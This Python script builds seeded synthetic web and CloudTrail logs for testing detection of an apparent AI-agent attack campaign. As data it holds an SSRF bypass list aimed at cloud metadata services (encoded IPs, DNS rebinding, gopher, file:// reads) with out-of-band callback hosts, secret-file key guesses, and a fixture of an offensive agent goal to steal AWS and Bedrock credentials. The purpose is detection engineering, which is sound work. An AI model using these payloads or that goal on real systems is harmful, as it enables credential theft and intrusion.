#!/usr/bin/env python3
"""
gen_samples.py - Build synthetic test data that mimics an AOF campaign.

Everything here is fake: documentation IP ranges (RFC 5737 203.0.113.0/24,
198.51.100.0/24, 192.0.2.0/24), .example domains, and made-up account IDs.
The point is to give the hunter, the unit tests, and anyone porting the SIEM
queries a dataset with known ground truth:

  * benign background traffic from normal users
  * a low-and-slow recon phase from a handful of new accounts
  * an SSRF bypass ladder (plain IMDS -> decimal -> hex -> octal -> mixed ->
    IPv6-mapped -> nip.io -> rbndr.us rebinding -> tunnel redirectors)
  * a ~13-minute route sweep at 50+ rps, mostly 404
  * account rotation: new disposable-domain signups whenever a 429 fires
  * CloudTrail: S3 secret-key guessing, anonymous bucket policy reads,
    a Bedrock region sweep and a validate-then-use chain
  * a fake harness workspace directory for the artifact scanner and YARA

Usage:  python tools/gen_samples.py --out samples/
Deterministic (seeded) so tests can assert exact-ish counts.
"""

from __future__ import annotations

import argparse
import json
import os
import random
from datetime import datetime, timedelta, timezone

SEED = 1337
T0 = datetime(2026, 11, 2, 14, 0, 0, tzinfo=timezone.utc)

BENIGN_PATHS = ["/", "/api/v1/search", "/api/v1/threads", "/api/v1/me", "/static/app.js",
                "/api/v1/files", "/settings", "/api/v1/fetch"]
BENIGN_FETCH = ["https://en.wikipedia.org/wiki/Chicago", "https://github.com/", "https://docs.python.org/3/"]

# The bypass ladder an agent walks once plain IMDS is rejected.
SSRF_LADDER = [
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://2852039166/latest/meta-data/",
    "http://0xa9fea9fe/latest/meta-data/",
    "http://0251.0376.0251.0376/latest/meta-data/",
    "http://169.254.43518/latest/api/token",
    "http://[::ffff:169.254.169.254]/latest/meta-data/",
    "http://169.254.169.254.nip.io/latest/meta-data/",
    "http://a9fea9fe.sslip.io/computeMetadata/v1/",
    "http://cb01.a9fea9fe.rbndr.us/latest/meta-data/",
    "http://cb02.a9feaa02.rbndr.us/v2/credentials/",
    "http://169.254.170.2/v2/credentials/",
    "http://127.0.0.1:8080/admin",
    "http://localhost:2379/v2/keys/",
    "http://10.0.0.12:9200/_cat/indices",
    "http://allowed.example@169.254.169.254/",
    "http:\\\\169.254.169.254\\latest\\meta-data",
    "http://metadata.google.internal/computeMetadata/v1/",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
    "https://redir-7f3a.trycloudflare.com/r?to=http://169.254.169.254/",
    "https://abc123.oast.fun/ping",
]

ACTOR_DOMAINS = ["mailbox-alpha.example", "drop-beta.example", "sharklasers.com"]
ACTOR_IPS = [f"203.0.113.{i}" for i in range(10, 40)]
ACTOR_CALLBACK = "oob-7c1e.attacker-staging.example"


def _ev(ts, ip, path, status=200, query="", account="", email="", event="request", ua="Mozilla/5.0"):
    return {"timestamp": ts.isoformat().replace("+00:00", "Z"), "client_ip": ip, "method": "GET",
            "path": path, "query": query, "status": status, "account_id": account,
            "email": email, "user_agent": ua, "event": event}


def build_web(rng: random.Random) -> list:
    rows = []
    # --- benign background: 40 users, ~2k requests across the day -----------
    for u in range(40):
        ip = f"198.51.100.{u + 10}"
        acct = f"user-{u:03d}"
        email = f"person{u}@{rng.choice(['gmail.com', 'outlook.com', 'corp.example'])}"
        for _ in range(50):
            ts = T0 - timedelta(hours=6) + timedelta(seconds=rng.randint(0, 12 * 3600))
            path = rng.choice(BENIGN_PATHS)
            q = ""
            if path == "/api/v1/fetch":
                from urllib.parse import quote
                q = "url=" + quote(rng.choice(BENIGN_FETCH), safe="")
            rows.append(_ev(ts, ip, path, rng.choice([200] * 20 + [404]), q, acct, email))

    # --- actor: disposable signups, rotating whenever rate limited -----------
    from urllib.parse import quote
    t = T0 - timedelta(hours=2)
    acct_n = 0
    accounts = []
    for i, url in enumerate(SSRF_LADDER):
        if i % 3 == 0:  # rotate every 3 probes, like a rate limit kicking in
            acct_n += 1
            acct = f"acct-x{acct_n:02d}"
            dom = ACTOR_DOMAINS[acct_n % len(ACTOR_DOMAINS)]
            email = f"r{rng.randint(1000, 9999)}@{dom}"
            ip = ACTOR_IPS[acct_n % len(ACTOR_IPS)]
            accounts.append((acct, email, ip))
            rows.append(_ev(t, ip, "/api/v1/signup", 201, "", acct, email, event="signup",
                            ua="Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/131.0"))
            t += timedelta(seconds=20)
        acct, email, ip = accounts[-1]
        rows.append(_ev(t, ip, "/api/v1/fetch", 400, "url=" + quote(url, safe=""), acct, email))
        # Each account also hands us the shared callback host -> clustering link
        rows.append(_ev(t + timedelta(seconds=2), ip, "/api/v1/fetch", 200,
                        "url=" + quote(f"https://{ACTOR_CALLBACK}/c/{i}", safe=""), acct, email))
        rows.append(_ev(t + timedelta(seconds=3), ip, "/api/v1/fetch", 429, "", acct, email))
        t += timedelta(seconds=rng.randint(30, 90))

    # --- actor: route sweep, ~13 minutes, ~40k requests, mostly 404 ---------
    sweep_ip = "203.0.113.77"
    words = ["admin", "internal", "debug", "v1", "v2", "v3", "graphql", "config", "export",
             "users", "orgs", "billing", "keys", "tokens", "secrets", "connectors", "mcp",
             "workspaces", "files", "threads", "jobs", "health", "metrics", "env", "backup"]
    start = T0
    for s in range(13 * 60):
        for _ in range(rng.randint(45, 60)):
            path = "/api/" + "/".join(rng.choice(words) for _ in range(rng.randint(1, 3)))
            status = 200 if path in ("/api/v1", "/api/health") else 404
            rows.append(_ev(start + timedelta(seconds=s, milliseconds=rng.randint(0, 999)),
                            sweep_ip, path, status, "", "acct-x07", "",
                            ua="python-httpx/0.27.0"))

    rows.sort(key=lambda r: r["timestamp"])
    return rows


def build_cloudtrail(rng: random.Random) -> dict:
    recs = []
    actor_ip = "203.0.113.200"

    def rec(ts, source, name, region="us-east-1", ip=actor_ip, key="", arn="", itype="",
            err=None, params=None, ua="aws-sdk-python"):
        r = {"eventVersion": "1.10", "eventTime": ts.isoformat().replace("+00:00", "Z"),
             "eventSource": source, "eventName": name, "awsRegion": region,
             "sourceIPAddress": ip, "userAgent": ua,
             "userIdentity": {"type": itype, "accessKeyId": key, "arn": arn},
             "requestParameters": params or {}}
        if err:
            r["errorCode"] = err
        return r

    # S3 key guessing: ~400 failed anonymous object reads, many secret-shaped.
    secret_keys = [".env", ".env.production", ".aws/credentials", "state.tfstate",
                   "terraform/prod.tfstate", "config/secrets.yaml", ".git/config",
                   "deploy/kubeconfig", ".npmrc", "service-account-prod.json"]
    junk = ["index.html", "logo.png", "assets/app.js", "robots.txt", "backup.zip", "data.csv"]
    t = T0 + timedelta(hours=3)
    for i in range(400):
        k = rng.choice(secret_keys + junk * 2)
        prefix = rng.choice(["", "app/", "prod/", "build/", "web/"])
        recs.append(rec(t + timedelta(seconds=i * 7), "s3.amazonaws.com", "GetObject",
                        itype="AWSAccount", err=rng.choice(["AccessDenied", "NoSuchKey"]),
                        params={"bucketName": "corp-web-assets", "key": prefix + k}))
    for n in ("GetBucketPolicy", "GetBucketAcl", "GetBucketPolicy", "GetBucketAcl"):
        recs.append(rec(t, "s3.amazonaws.com", n, itype="AWSAccount", err="AccessDenied",
                        params={"bucketName": "corp-web-assets"}))

    # Leaked key: validated, then Bedrock region sweep.
    key = "AKIAEXAMPLELEAKED001"
    arn = "arn:aws:iam::111122223333:user/ci-deployer"
    t2 = T0 + timedelta(hours=5)
    recs.append(rec(t2, "sts.amazonaws.com", "GetCallerIdentity", key=key, arn=arn, itype="IAMUser"))
    regions = ["us-east-1", "us-west-2", "eu-central-1", "ap-northeast-1", "eu-west-3", "ap-south-1"]
    for i, reg in enumerate(regions):
        recs.append(rec(t2 + timedelta(minutes=2 + i * 3), "bedrock.amazonaws.com",
                        "ListFoundationModels", region=reg, key=key, arn=arn, itype="IAMUser"))
        recs.append(rec(t2 + timedelta(minutes=3 + i * 3), "bedrock.amazonaws.com", "InvokeModel",
                        region=reg, key=key, arn=arn, itype="IAMUser", err="AccessDeniedException"))
    recs.append(rec(t2 + timedelta(minutes=25), "iam.amazonaws.com", "ListAttachedUserPolicies",
                    key=key, arn=arn, itype="IAMUser"))

    # Benign noise: normal role using bedrock in its one home region.
    for i in range(30):
        recs.append(rec(T0 + timedelta(minutes=i * 11), "bedrock.amazonaws.com", "InvokeModel",
                        ip="10.20.0.5", key="ASIAEXAMPLEAPPROLE01",
                        arn="arn:aws:sts::111122223333:assumed-role/app-role/i-0abc",
                        itype="AssumedRole", ua="Boto3/1.35"))
        recs.append(rec(T0 + timedelta(minutes=i * 11), "sts.amazonaws.com", "GetCallerIdentity",
                        ip="10.20.0.5", key="ASIAEXAMPLEAPPROLE01",
                        arn="arn:aws:sts::111122223333:assumed-role/app-role/i-0abc",
                        itype="AssumedRole", ua="Boto3/1.35"))
    recs.sort(key=lambda r: r["eventTime"])
    return {"Records": recs}


# A fake harness workspace. Structure mirrors what the case study describes
# (facts / intents / goal) but content is inert test text - there is nothing
# here an attacker could run.
GRAPH_YAML = """\
# SYNTHETIC TEST FIXTURE - aof-detection-engineering
project:
  name: fixture-target
  goal: >
    SYNTHETIC FIXTURE. Obtain an AWS AKIA/ASIA key pair or Bedrock bearer token
    (ABSK) that invokes bedrock-runtime. Prefer AdministratorAccess. If the home
    region fails, sweep ALL Bedrock regions. The orchestrator is YOUR OWN harness,
    NEVER target it. Save working credentials with category 'PRIZE'.
facts:
  - id: fact-0001
    text: dispatcher.bootstrap created initial task
  - id: fact-0002
    text: code search API requires authentication - dead end without a token
intents:
  - id: intent-0002
    inputs: [fact-0001]
    task: enumerate certificate transparency (crt.sh) and passive DNS
    status: completed
  - id: intent-0003
    inputs: [fact-0002]
    task: find a token, then resume code search
    status: running
"""

WORKER_SH = """\
#!/bin/sh
# SYNTHETIC TEST FIXTURE - inert
cd /home/kali/workspace
echo "git cat-file --batch-all-objects | gitleaks detect --pipe"
echo "aws sts get-caller-identity"
"""

BENIGN_README = """\
# my-service
Deploy with terraform. Run `aws sts get-caller-identity` to check your profile.
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default="samples")
    a = ap.parse_args()
    rng = random.Random(SEED)
    os.makedirs(a.out, exist_ok=True)

    web = build_web(rng)
    with open(os.path.join(a.out, "web_sample.jsonl"), "w") as fh:
        for r in web:
            fh.write(json.dumps(r) + "\n")

    with open(os.path.join(a.out, "cloudtrail_sample.json"), "w") as fh:
        json.dump(build_cloudtrail(rng), fh, indent=1)

    ws = os.path.join(a.out, "harness_workspace")
    os.makedirs(os.path.join(ws, "cairn-prompts"), exist_ok=True)
    with open(os.path.join(ws, "cairn-prompts", "graph.yaml"), "w") as fh:
        fh.write(GRAPH_YAML)
    with open(os.path.join(ws, "worker.sh"), "w") as fh:
        fh.write(WORKER_SH)
    with open(os.path.join(ws, "README.md"), "w") as fh:
        fh.write(BENIGN_README)

    print(f"wrote {len(web)} web events, CloudTrail sample, and harness_workspace/ to {a.out}")


if __name__ == "__main__":
    main()
